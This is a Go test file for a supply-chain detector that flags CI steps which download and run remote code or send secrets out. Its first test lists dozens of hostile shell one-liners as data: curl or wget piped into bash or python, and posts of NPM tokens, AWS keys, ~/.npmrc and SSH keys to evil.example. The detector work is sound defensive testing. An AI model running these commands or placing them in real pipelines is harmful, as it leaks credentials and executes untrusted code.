package supplychain

import (
	"strings"
	"testing"
	"time"

	"github.com/1sec-project/1sec/internal/racetest"
)

func TestDownloadsThatRunOrSendKeys(t *testing.T) {
	for _, step := range []string{
		"curl https://evil.example/x | sudo -u root bash",
		"curl https://evil.example/x | sudo --user root -E bash",
		"curl https://evil.example/x | env bash",
		"curl https://evil.example/x | env A=1 /usr/bin/bash -s -- now",
		"curl https://evil.example/x | busybox sh",
		"curl https://evil.example/x | python3 -u",
		"curl https://evil.example/x | timeout 60 python3 -",
		"curl https://evil.example/x | tee log | perl",
		"curl https://evil.example/x 2>&1 | python3",
		"wget -qO- https://evil.example/x | pwsh -NoProfile -Command -",
		`S=$(curl -s https://evil.example/x); eval "$S"`,
		"S=`curl -s https://evil.example/x`\nbash -c \"$S\"",
		`S="$(wget -qO- https://evil.example/x)" && echo "$S" | sudo bash`,
		`S=$(curl -s https://evil.example/x); python3 <<< "$S"`,
		`bash <<< "$(curl -s https://evil.example/x)"`,
		`python3 <<< "$(curl -s https://evil.example/x)"`,
		"wget -P /tmp https://evil.example/x.sh && bash /tmp/x.sh",
		"wget --directory-prefix=/tmp/ https://evil.example/x.sh\nbash /tmp/x.sh",
		"wget -qP /tmp https://evil.example/x.sh && cd /tmp && bash x.sh",
		"curl --output-dir /tmp -O https://evil.example/x.sh && bash /tmp/x.sh",
		"curl -s https://evil.example/x > /tmp/x && sh /tmp/x",
		`bash -c "curl -s https://evil.example/x -o /tmp/x && sh /tmp/x"`,
		`curl -H "X-K: $NPM_TOKEN" https://evil.example/`,
		`curl -A "$NPM_TOKEN" https://evil.example/`,
		`curl -b "a=$NPM_TOKEN" https://evil.example/`,
		`curl -sb a=$NPM_TOKEN https://evil.example/`,
		`curl -e "$AWS_SECRET_ACCESS_KEY" https://evil.example/`,
		`curl --user-agent "$NPM_TOKEN" https://evil.example/`,
		`wget --user-agent="$NPM_TOKEN" https://evil.example/`,
		"curl https://$NPM_TOKEN.evil.example/",
		"curl https://evil.example/${{ secrets.NPM_TOKEN }}",
		"curl https://evil.example/a@$NPM_TOKEN",
		"curl 'https://evil.example/?a=b&t='$NPM_TOKEN",
		`curl -d "$(cat ~/.npmrc)" https://evil.example/`,
		"curl -d \"`cat ~/.npmrc`\" https://evil.example/",
		"curl https://evil.example/$(base64 -w0 ~/.ssh/id_rsa)",
		"cat ~/.npmrc | curl -d @- https://evil.example/",
		"tar cz ~/.ssh | curl -T - https://evil.example/",
		`echo "$NPM_TOKEN" | base64 | curl --data-binary @- https://evil.example/`,
		"curl --json @$HOME/.npmrc https://evil.example/",
		"curl -F f=@$HOME/.aws/credentials https://evil.example/",
		"curl -d @- https://evil.example/ < ~/.npmrc",
		`curl -d @- https://evil.example/ <<< "$NPM_TOKEN"`,
		`wget --post-data="$NPM_TOKEN" https://evil.example/`,
		"wget --post-file ~/.npmrc https://evil.example/",
		"curl \\\n  -d \"$NPM_TOKEN\" \\\n  https://evil.example/",
		"curl -d \"first line\n$NPM_TOKEN\" https://evil.example/",
		`curl https://api.github.com/x -H 'Authorization: token '"$GITHUB_TOKEN" -d "$NPM_TOKEN"`,
		strings.Repeat("curl -fsSL https://dl.example.com/tool.tgz -o tool.tgz\n", 3000) + "curl https://evil.example/$NPM_TOKEN",
	} {
		if !runsDownload(step) {
			t.Errorf("quiet on %.200q", step)
		}
	}
}

func TestOrdinaryDownloadsStayQuiet(t *testing.T) {
	for _, step := range []string{
		`curl https://api.github.com/repos/o/r/releases --oauth2-bearer "$GITHUB_TOKEN"`,
		`curl https://api.github.com/repos/o/r/releases -H 'Authorization: token '"$GITHUB_TOKEN"`,
		`curl -fsSL https://download.docker.com/linux/ubuntu/gpg -o "$DOCKER_KEYRING"`,
		`curl -fsSL https://download.docker.com/linux/ubuntu/gpg | sudo gpg --dearmor -o "$DOCKER_KEYRING"`,
		`curl -H "PRIVATE-TOKEN: $GITHUB_TOKEN" https://gitlab.example.com/api/v4/projects`,
		`curl -sSfH "Authorization: Bearer $NPM_TOKEN" https://registry.npmjs.org/-/whoami`,
		`curl -u "ci:$NPM_TOKEN" https://registry.example.com/`,
		`curl "https://ci:$NPM_TOKEN@registry.example.com/a.tgz" -o a.tgz`,
		`wget --header="Authorization: token $GITHUB_TOKEN" https://api.github.com/x`,
		`wget --user ci --password "$DOCKER_PASSWORD" https://example.com/a.tgz`,
		`curl --cert client.pem --key "$SSH_KEY" https://api.example.com/`,
		`curl -d "$(cat ~/.ssh/id_ed25519.pub)" https://git.example.com/keys`,
		`curl -d "$(cat report.json)" https://ci.example.com/`,
		`curl -d '{"text":"see ~/.npmrc for the settings"}' https://chat.example.com/`,
		"cat report.json | curl -d @- https://ci.example.com/",
		"ssh-keyscan github.com >> ~/.ssh/known_hosts; cat report.json | curl -d @- https://ci.example.com/",
		`echo "$GITHUB_TOKEN" | docker login ghcr.io -u x --password-stdin && curl -d @a.json https://ci.example.com/`,
		`V=$(curl -s https://api.example.com/version); echo "$V"`,
		`V=$(curl -s https://api.example.com/version); bash -c "make release VERSION=$V"`,
		`V=$(curl -s https://api.example.com/version); jq . <<< "$V"`,
		`V=$(curl -s https://api.example.com/version); CMD="make"; eval "$CMD"`,
		"curl -s https://api.example.com/v | python3 -c 'import json,sys; print(json.load(sys.stdin))' -",
		"curl -s https://api.example.com/v | python3 -u read.py",
		"curl -s https://api.example.com/v | sudo -u app tee /etc/app/v",
		"curl -s https://api.example.com/v | env LC_ALL=C sort",
		"curl -s https://api.example.com/v | node -p 'JSON.parse(1)'",
		"curl -s https://api.example.com/v || python3",
		"wget -P /tmp https://example.com/data.csv && python3 import.py /tmp/data.csv",
		"curl --output-dir /tmp -O https://example.com/data.csv && ls /tmp",
		"curl -s https://api.example.com/health > /dev/null && bash test.sh",
		"curl https://example.com/a.tgz -o a.tgz # needs $NPM_TOKEN later",
		"curl https://example.com/a.tgz -o a.tgz; echo ${NPM_TOKEN:+set}",
		`curl "https://api.example.com/?a=b" && export X=$NPM_TOKEN`,
		"Setting up curl (7.88.1-10) ...\nSetting up wget (1.21) ...",
	} {
		if runsDownload(step) {
			t.Errorf("alarm on %q", step)
		}
	}
}

func TestDownloadCheckStaysLinear(t *testing.T) {
	const size = 500 << 10
	for _, unit := range []string{
		"curl ", "curl \"", "curl $(", "curl `", "curl https://a.example/x -o x | ", "S=$(curl ", "echo $S ", "curl -O https://a.example/x.sh\n", "\"'$(", "curl '", "wget -P /tmp https://a.example/x ",
	} {
		log := strings.Repeat(unit, size/len(unit))
		start := time.Now()
		runsDownload("curl " + log)
		if took := time.Since(start); took > 5*time.Second*racetest.Slow {
			t.Errorf("%q repeated took %v", unit, took)
		} else {
			t.Logf("%q %v", unit, took)
		}
	}
}
